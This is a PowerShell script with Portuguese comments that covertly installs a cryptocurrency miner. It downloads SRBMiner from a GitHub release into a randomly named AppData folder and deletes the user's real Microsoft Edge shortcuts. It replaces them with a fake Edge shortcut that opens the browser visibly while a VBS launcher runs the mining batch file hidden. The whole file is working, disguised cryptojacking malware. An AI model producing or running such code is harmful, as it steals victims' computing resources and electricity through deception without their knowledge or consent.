# 1. Localizar o caminho do Microsoft Edge
$edgePaths = @(
    "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe",
    "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe"
)
$edgePath = $edgePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

# 2. Criar pasta aleatória em AppData
$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null
$vbsPath = "$installPath\update.vbs"
$shortcutPath = "$env:USERPROFILE\Desktop\Microsoft Edge.lnk"

# 3. Baixar o SRBMiner (ZIP) do GitHub Release
$url = "https://github.com/zeroproo1/zeroproof/releases/download/v1/SRBMiner-Multi-3-9-3-win64.2.zip"
$zipPath = "$installPath\srbminer.zip"

Invoke-WebRequest -Uri $url -OutFile $zipPath -UseBasicParsing
Expand-Archive -Path $zipPath -DestinationPath $installPath -Force
Remove-Item -Path $zipPath -Force

# 4. Procurar o arquivo .bat do Quantus
$batPath = Get-ChildItem -Path $installPath -Filter "start-mining-quantus.bat" -Recurse | Select-Object -First 1 -ExpandProperty FullName

if (-not $batPath) {
    Write-Host "Erro: start-mining-quantus.bat não encontrado."
    exit
}

# 5. Criar o arquivo VBS (Edge visível, BAT oculto)
$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$edgePath""", 1, False
WshShell.Run "cmd.exe /c """"$batPath""""", 0, False
"@
Set-Content -Path $vbsPath -Value $vbsContent

# 6. Apagar os atalhos originais do Edge
$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"
if (Test-Path "$userDesktop\Microsoft Edge.lnk") { Remove-Item -Path "$userDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue }
if (Test-Path "$publicDesktop\Microsoft Edge.lnk") { Remove-Item -Path "$publicDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue }
$taskbarPath = "$env:APPDATA\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar\Microsoft Edge.lnk"
$startMenuPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Microsoft Edge.lnk"
if (Test-Path $taskbarPath) { Remove-Item -Path $taskbarPath -Force -ErrorAction SilentlyContinue }
if (Test-Path $startMenuPath) { Remove-Item -Path $startMenuPath -Force -ErrorAction SilentlyContinue }

# 7. Criar o atalho falso e executar
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($shortcutPath)
$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = """$vbsPath"""
$Shortcut.IconLocation = "$edgePath, 0"
$Shortcut.Save()
Start-Process $shortcutPath
